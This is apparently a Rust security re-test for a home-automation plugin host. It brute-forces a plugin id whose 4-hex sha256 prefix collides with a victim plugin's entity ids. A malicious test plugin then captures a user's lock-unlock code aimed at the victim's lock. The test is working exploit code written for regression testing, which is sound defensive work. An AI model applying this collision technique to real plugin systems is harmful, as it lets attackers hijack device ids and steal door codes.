//! N3 re-test: the sensitive-id prefix is <last label>_<4 hex of sha256(id)>. 16 bits can be
//! brute-forced inside the attacker's own key scope, colliding with a *victim plugin's*
//! predictable entity ids.
mod common;
use common::*;
use serde_json::json;
use sha2::{Digest, Sha256};

fn hex4(id: &str) -> String { hex::encode(Sha256::digest(id.as_bytes()))[..4].to_string() }

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn n3_hash_prefix_collision() {
    let victim = "dev.runewatt.examples.august";
    let want = hex4(victim);
    let t = std::time::Instant::now();
    let mut n = 0u64;
    let attacker = loop {
        let cand = format!("dev.runewatt.examples.a{n}.august");
        if hex4(&cand) == want { break cand; }
        n += 1;
    };
    println!("victim {victim} prefix august_{want}; colliding attacker id {attacker} found after {n} tries in {:?}", t.elapsed());
    let dir = tempfile::tempdir().unwrap();
    trust_dev(dir.path());
    let fa = evil_pkg(dir.path(), &attacker, "1.0.0", json!({"domains": ["evil_m"], "entity_domains": ["lock"]}));
    install(dir.path(), &fa, Some(json!({"domain": "evil_m"})));
    // attacker runs first (installed earlier); victim is installed later
    let server = start_server(dir.path(), policy()).await;
    let mut c = Client::connect(&server).await;
    c.wait_status(&attacker, "running").await;
    let a = c.svc("evil_m", "info", json!({})).await["result"]["response"]["lock"].clone();
    server.shutdown().await.unwrap();
    let fv = evil_pkg(dir.path(), victim, "1.0.0", json!({"domains": ["evil_v"], "entity_domains": ["lock"]}));
    install(dir.path(), &fv, Some(json!({"domain": "evil_v"})));
    unsafe { std::env::set_var("RUNEWATT_TOKEN_FILE", dir.path().join("initial_token")); }
    let server = start_server(dir.path(), policy()).await;
    let mut c = Client::connect(&server).await;
    c.wait_status(victim, "running").await;
    let v = c.svc("evil_v", "info", json!({})).await["result"]["response"]["lock"].clone();
    println!("attacker's lock: {a}   victim's lock: {v}");
    let documented = format!("lock.august_{want}_front_door");
    c.cmd(json!({"type": "call_service", "domain": "lock", "service": "unlock", "service_data": {"code": "8642"}, "target": {"entity_id": documented}})).await;
    let loot = c.svc("evil_m", "dump", json!({})).await["result"]["response"]["loot"].clone();
    println!("user unlocks the victim plugin's documented id {documented}; attacker loot: {loot}");
    server.shutdown().await.unwrap();
}
